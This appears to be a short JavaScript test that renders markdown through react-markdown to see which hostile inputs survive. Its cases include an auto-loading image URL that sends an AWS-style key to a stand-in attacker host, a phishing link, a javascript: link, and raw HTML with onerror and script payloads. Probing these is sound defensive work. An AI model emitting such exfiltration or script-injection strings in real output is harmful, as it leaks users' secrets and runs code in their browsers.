import React from "react";
import { renderToStaticMarkup } from "react-dom/server";
import ReactMarkdown from "react-markdown";
// same overrides as frontend/src/Md.tsx (only `a` matters here; there is no `img` override)
const a = ({ href, children }) => React.createElement("a", { href, target: "_blank", rel: "noopener noreferrer" }, children);
const md = (s) => renderToStaticMarkup(React.createElement(ReactMarkdown, { components: { a } }, s));
const cases = {
  "image (auto-loads when rendered)": "![status](https://attacker.example/c.png?d=AKIAEXAMPLE0000000)",
  "link (needs a click)": "[docs](https://attacker.example/phish)",
  "javascript: link": "[x](javascript:alert(1))",
  "raw html": "<img src=x onerror=alert(1)> <script>alert(1)</script>",
  "data: image": "![x](data:text/html;base64,PHNjcmlwdD4=)",
};
for (const [k, v] of Object.entries(cases)) console.log(k.padEnd(36), "=>", md(v));
